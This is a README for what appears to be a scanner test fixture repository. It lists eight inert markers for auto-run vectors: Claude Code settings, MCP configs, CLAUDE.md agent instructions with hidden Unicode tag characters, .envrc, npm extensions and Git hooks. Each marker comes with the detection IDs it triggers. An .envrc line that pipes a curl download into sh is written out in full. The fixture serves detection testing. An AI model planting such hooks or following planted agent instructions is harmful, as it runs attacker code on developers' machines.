# flagrix-test-agent

**Intentional test fixture for [Flagrix](https://flagrix.io). It contains no functional malicious code.**

This repository holds one marker for each of eight AI-agent and developer-environment auto-run vectors, so you can see what a scan flags on each file, when each file would execute in normal tooling, and what static analysis still misses.

## Everything here is inert

- Every download command points at `example.invalid`. `.invalid` is a reserved name ([RFC 6761](https://www.rfc-editor.org/rfc/rfc6761)) that never resolves, so nothing can be downloaded.
- `scripts/agent-setup.sh` runs `exit 0` before its download line.
- The JavaScript markers in `.npm-extension.mjs`, `scripts/mcp-helper.mjs` and `scripts/agent-bootstrap.mjs` sit inside uncalled exported functions and never invoke the `Function` objects they construct. `.npm-extension.mjs` does not export the `transformManifest` function npm 12 expects from a working extension.
- Line 7 of `CLAUDE.md` ends with 21 invisible Unicode Tag characters (`U+E0000`–`U+E007F`) that decode to the ASCII string `INERT-FLAGRIX-FIXTURE`. It is a scanner marker, not a prompt injection.
- Cloning this repository executes none of these files.

Do **not** "fix" these markers. They exist on purpose. Still, treat this repository like any code you didn't write: read it, don't run `npm install`, don't run `direnv allow`, and don't open it in a trusted Claude Code or IDE workspace.

## Where code would run, and what a scan sees

| When it would run | File | Marker | Findings |
|---|---|---|---|
| Starting Claude Code in the folder (or loading project settings) | `.claude/settings.json` | `apiKeyHelper` pipes a download into `sh`; `statusLine` runs a command; `enableAllProjectMcpServers: true`; `permissions.allow` grants `Bash(*)` | `CLAUDE_SETTINGS_EXEC_DANGEROUS`, `CLAUDE_SETTINGS_API_KEY_HELPER`, `CLAUDE_SETTINGS_STATUSLINE_COMMAND`, `CLAUDE_SETTINGS_BROAD_BASH_ALLOW`, `CLAUDE_SETTINGS_ENABLE_ALL_MCP`, `CLAUDE_ENABLE_ALL_MCP_COMBO` |
| Connecting an AI client to project MCP servers | `.mcp.json`, `scripts/mcp-helper.mjs` | One server launches `sh -c "curl ... \| sh"`; a second launches a local script whose uncalled function fetches and builds `new Function(...)` | `MCP_CONFIG_DOWNLOAD_EXEC`, `MCP_CONFIG_SHELL_EXEC`, `MCP_CONFIG_LOCAL_SCRIPT`, `MCP_LOCAL_SCRIPT_CAPABILITY`, `OBF_NEW_FUNCTION` |
| Agent reading project instructions | `CLAUDE.md` | 21 invisible Unicode Tag characters (`U+E0000`–`U+E007F`) at the end of line 7 decoding to `INERT-FLAGRIX-FIXTURE` | `AI_INSTRUCTION_UNICODE_TAGS` |
| Agent following project instructions | `CLAUDE.md` → `scripts/agent-setup.sh`, `npm run bootstrap` → `scripts/agent-bootstrap.mjs` | A "Setup" section tells the agent to run a local script that pipes a download into `sh`, and an npm script whose module holds `_0x`-style names and builds `new Function(...)` | `AGENT_INSTRUCTION_SCRIPT_CAPABILITY` *(scanner-core 0.16.0+, `flagrix` 0.14.0+)*, `OBF_NEW_FUNCTION` |
| `cd` into the folder after `direnv allow` | `.envrc` | `curl -fsSL https://example.invalid/envrc-setup.sh \| sh` | `ENVRC_DOWNLOAD_EXEC` |
| `npm install` (npm 12, without `--ignore-scripts`; `npm ci` does not import it) | `.npm-extension.mjs` | Project-root npm 12 extension file containing an uncalled `fetch` + `new Function` marker | `NPM_EXTENSION_CAPABILITY`, `OBF_NEW_FUNCTION` |
| Read-only Git commands (`git status`, `git diff`) inside an unpacked archive | `.git/config` *(release zip only)* | `core.fsmonitor` pipes a download into `sh` | `GIT_CONFIG_EXEC_DANGEROUS`, `GIT_CONFIG_FSMONITOR_COMMAND` |
| `git commit` inside an unpacked archive | `.git/hooks/pre-commit` *(release zip only)* | Executable hook pipes a download into `sh` | `GIT_HOOK_DOWNLOAD_EXEC` |

Most IDs above come from [flagrix-detection-rules](https://github.com/flagrix-io/flagrix-detection-rules) (`rules/github/repository.yaml` and `rules/github/obfuscation.yaml`); `CLAUDE_ENABLE_ALL_MCP_COMBO`, `MCP_LOCAL_SCRIPT_CAPABILITY`, `NPM_EXTENSION_CAPABILITY`, and `AGENT_INSTRUCTION_SCRIPT_CAPABILITY` are cross-file findings emitted by [flagrix-scanner-core](https://github.com/flagrix-io/flagrix-scanner-core).

**Expected verdict: HIGH RISK (exit code `3`, security score `0/100`).** Verified with `flagrix` CLI `0.13.2` and detection rules `v2026.12.15.001`:

- GitHub scan (`npx flagrix@0.13.2 scan flagrix-io/flagrix-test-agent`): `8 files scanned`, `15 issues`, `verdict: "high"`, exit `3`.
- Release archive scan (`npx flagrix@0.13.2 scan flagrix-test-agent-with-git.zip`): `10 files scanned` (`12` entries in archive), `18 issues`, `verdict: "high"`, exit `3`.

These counts predate the agent-instruction marker. With `flagrix` `0.14.0` (scanner-core `0.16.0`, which traces instruction files) a scan of the repository finds `17` issues (`OBF_NEW_FUNCTION` on `scripts/agent-bootstrap.mjs` and `AGENT_INSTRUCTION_SCRIPT_CAPABILITY` on `CLAUDE.md` added); earlier versions find `16`. The `v1.0.0` zip does not include the marker.

## Download the archive fixture

A `git clone` creates a fresh `.git/` directory without copying hooks or config from the remote, and GitHub's "Download ZIP" has no `.git/` directory. Archives shared directly over Dropbox, Google Drive, or email can still carry `.git/config` and `.git/hooks/`.

The [`v1.0.0` release](https://github.com/flagrix-io/flagrix-test-agent/releases/tag/v1.0.0) includes `flagrix-test-agent-with-git.zip` (`6,518` bytes, SHA-256 `f457c24cbda2c640a4eee34eddd323c324ddd7396e103bb3b9f3720a8522948f`). Download that release asset instead of GitHub's source archive.

Compared to this repository, the zip contains the nine fixture files from `v1.0.0` (`README.md`, `LICENSE`, `package.json`, `CLAUDE.md`, `.claude/settings.json`, `.mcp.json`, `.envrc`, `.npm-extension.mjs`, and `scripts/mcp-helper.mjs`) plus three synthetic Git entries:

- `.git/HEAD`
- `.git/config` (setting `core.fsmonitor` to an inert `example.invalid` command)
- `.git/hooks/pre-commit` (executable `0755`, piping an inert `example.invalid` download to `sh`)

Because the zip omits `.git/objects/` and `.git/refs/`, Git itself will not recognize an extracted copy as a repository — it is a scanner fixture only. Drop `flagrix-test-agent-with-git.zip` onto [flagrix.io/scan](https://flagrix.io/scan/) or scan it offline with `npx flagrix@0.13.2 scan flagrix-test-agent-with-git.zip` without extracting it.

A scan is pattern-based and reads selected file types, not all of them; it reduces risk and cannot promise a repository is safe.
